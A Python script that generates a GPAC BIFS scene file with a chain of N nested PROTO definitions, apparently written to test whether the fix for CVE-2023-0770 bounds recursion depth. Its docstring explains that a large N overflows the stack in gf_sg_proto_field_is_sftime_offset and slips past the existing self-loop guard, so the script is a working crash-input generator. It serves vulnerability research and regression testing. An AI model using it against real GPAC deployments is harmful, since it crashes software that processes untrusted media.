#!/usr/bin/env python3
"""Generate a BIFS .bt scene with a chain of N nested PROTOs for gpac.cve-2023-0770.

Each PROTO P_k (k=0..N-1) declares one exposedField SFTime `s`.  P_0's body
is a TimeSensor whose startTime IS s (the leaf that makes the field an
SFTime offset).  P_k (k>=1) body is a single instance of P_{k-1} with its s
field IS-routed to P_k's s field.  The scene instantiates P_{N-1} with an
SFTime field value, so decoding that field calls
gf_sg_proto_field_is_sftime_offset on the top instance, which recurses
P_{N-1} -> P_{N-2} -> ... -> P_0, a chain of N distinct proto instances.

This probes the invariant that the recursion is depth-bounded.  The chain is
acyclic and terminates, but its depth equals N, so a large N overruns the
stack in the recursive function itself, the same fault as the reported
self-loop, which the developer self-guard (r->ToNode==node) does not bound
because every node in the chain is distinct.  Usage:
    protorecur_gen_chain.py N > chain.bt
"""
import sys

N = int(sys.argv[1])

IOD = """InitialObjectDescriptor {
 objectDescriptorID 1
 audioProfileLevelIndication 255
 visualProfileLevelIndication 254
 sceneProfileLevelIndication 1
 graphicsProfileLevelIndication 1
 ODProfileLevelIndication 1
 esDescr [
  ES_Descriptor {
   ES_ID 1
   decConfigDescr DecoderConfigDescriptor {
    streamType 3
    decSpecificInfo BIFSConfig {
     isCommandStream true
     pixelMetric true
     pixelWidth 600
     pixelHeight 400
    }
   }
  }
 ]
}
"""

out = [IOD]
# P_0: leaf proto, s IS TimeSensor.startTime; body wrapped in a renderable
# grouping node so the BT dumper has a valid body root to walk.
out.append("PROTO P0 [ exposedField SFTime s 0 ] {\n Transform2D { children [ DEF TS TimeSensor { startTime IS s cycleInterval 4 } ] }\n}\n")
# P_k: body is a grouping node whose child is an instance of P_{k-1}, its s IS s
for k in range(1, N):
    out.append("PROTO P%d [ exposedField SFTime s 0 ] {\n Transform2D { children [ P%d { s IS s } ] }\n}\n" % (k, k - 1))
# scene: instantiate the top proto with an SFTime value
out.append("OrderedGroup {\n children [\n  DEF ROOT P%d { s 1 }\n ]\n}\n" % (N - 1))
sys.stdout.write("".join(out))
